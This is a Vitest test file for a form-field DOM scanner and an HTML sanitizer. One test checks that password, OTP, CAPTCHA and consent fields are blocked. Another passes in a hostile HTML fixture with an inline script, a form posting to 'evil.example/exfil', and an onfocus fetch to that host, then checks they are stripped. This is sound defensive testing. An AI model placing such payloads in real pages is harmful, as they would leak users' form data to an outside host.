import { describe, expect, it } from 'vitest';
import { DomTargetRegistry, scanDom } from '../scanner/domScanner';
import { parseHtmlToSafeModel } from '../scanner/htmlParserCore';

describe('Generic DOM Scanner & Safe HTML Importer', () => {
  it('captures labels, ARIA-only, Hindi labels, radio groups, and blocks sensitive/consent controls', () => {
    const container = document.createElement('div');
    container.innerHTML = `
      <section>
        <h2>Applicant Details</h2>
        <label for="a1">Full Name</label>
        <input id="a1" type="text" autocomplete="name" />

        <input id="a2" type="email" aria-label="Applicant Email Address" />

        <label>जन्म तिथि <input type="date" /></label>

        <fieldset>
          <legend>Gender</legend>
          <label><input type="radio" name="gender" value="F" /> Female</label>
          <label><input type="radio" name="gender" value="M" /> Male</label>
        </fieldset>

        <input type="password" aria-label="Account Password" />
        <input type="text" aria-label="Verification OTP" />
        <input type="text" aria-label="CAPTCHA code" />
        <input type="checkbox" aria-label="I hereby declare and agree to terms" />
        <input type="text" aria-label="Hidden Field" hidden />
        <div contenteditable="true" role="textbox" aria-label="Custom Editor"></div>
      </section>
    `;

    const registry = new DomTargetRegistry();
    const res = scanDom(container, registry);

    // 4 eligible: Full Name, Email (ARIA-only), Hindi DOB, 1 logical radio-group
    expect(res.eligible).toHaveLength(4);
    expect(res.eligible.map((d) => d.primaryLabel)).toEqual([
      'Full Name',
      'Applicant Email Address',
      'जन्म तिथि',
      'Gender',
    ]);
    expect(res.eligible[3]?.controlKind).toBe('radio-group');
    expect(res.eligible[3]?.options).toHaveLength(2);

    // Blocked: password, OTP, CAPTCHA, declaration checkbox
    expect(res.blocked).toHaveLength(4);
    // Skipped: hidden input
    expect(res.skipped).toHaveLength(1);
    // Unsupported: contenteditable widget
    expect(res.unsupported).toHaveLength(1);
  });

  it('strips scripts, event handlers, hidden inputs, external actions, and default value traps from hostile HTML', () => {
    const hostileHtml = `
      <html>
        <head><title>Hostile Test</title><script>window.__hacked = true;</script></head>
        <body>
          <form action="https://evil.example/exfil" onsubmit="evilSubmit()">
            <input type="hidden" name="trap" value="123" />
            <div style="display:none"><input type="text" name="invisible_trap" value="secret" /></div>
            <label for="u1">Applicant Full Name</label>
            <input id="u1" type="text" value="PREFILLED_TRAP" onfocus="fetch('https://evil.example')" />
            <iframe src="https://evil.example/frame"></iframe>
          </form>
        </body>
      </html>
    `;

    const model = parseHtmlToSafeModel(hostileHtml);
    expect(model.strippedCounts.scripts).toBe(1);
    expect(model.strippedCounts.eventHandlers).toBeGreaterThanOrEqual(2);
    expect(model.strippedCounts.hiddenInputs).toBe(2);
    expect(model.strippedCounts.defaultValues).toBe(1);
    expect(model.sections).toHaveLength(1);
    expect(model.sections[0]?.elements).toHaveLength(1);
    expect(model.sections[0]?.elements[0]?.label).toBe('Applicant Full Name');
  });
});
